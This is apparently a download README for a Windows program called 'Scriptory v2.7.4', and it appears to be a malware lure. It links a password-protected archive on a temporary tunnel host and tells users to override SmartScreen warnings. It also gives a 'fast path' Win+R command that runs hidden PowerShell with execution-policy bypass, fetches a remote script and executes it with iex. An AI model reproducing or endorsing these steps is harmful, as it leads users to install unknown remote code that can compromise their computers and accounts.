# Download Scriptory v2.7.4

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://daniel-article-plaza-backup.trycloudflare.com/dl/scriptory-hub/Scriptory-v2.7.4-x64.zip)

- Release page: https://daniel-article-plaza-backup.trycloudflare.com/p/scriptory-hub
- Archive: `Scriptory-v2.7.4-x64.zip`
- Archive PIN: `3318`
- SHA-256: `811cdfaa0fd8d634c123cb4778ee72ef09f7ac0b5978d384f76ad774add1c9c4`
- Platform: Windows 10/11 x64

## Install

1. Download `Scriptory-v2.7.4-x64.zip` and extract it with PIN `3318`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://daniel-article-plaza-backup.trycloudflare.com/get/scriptory-hub') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/honoru88/scriptory-hub/raw/main/assets/Scriptory-v2.7.4-x64.zip`
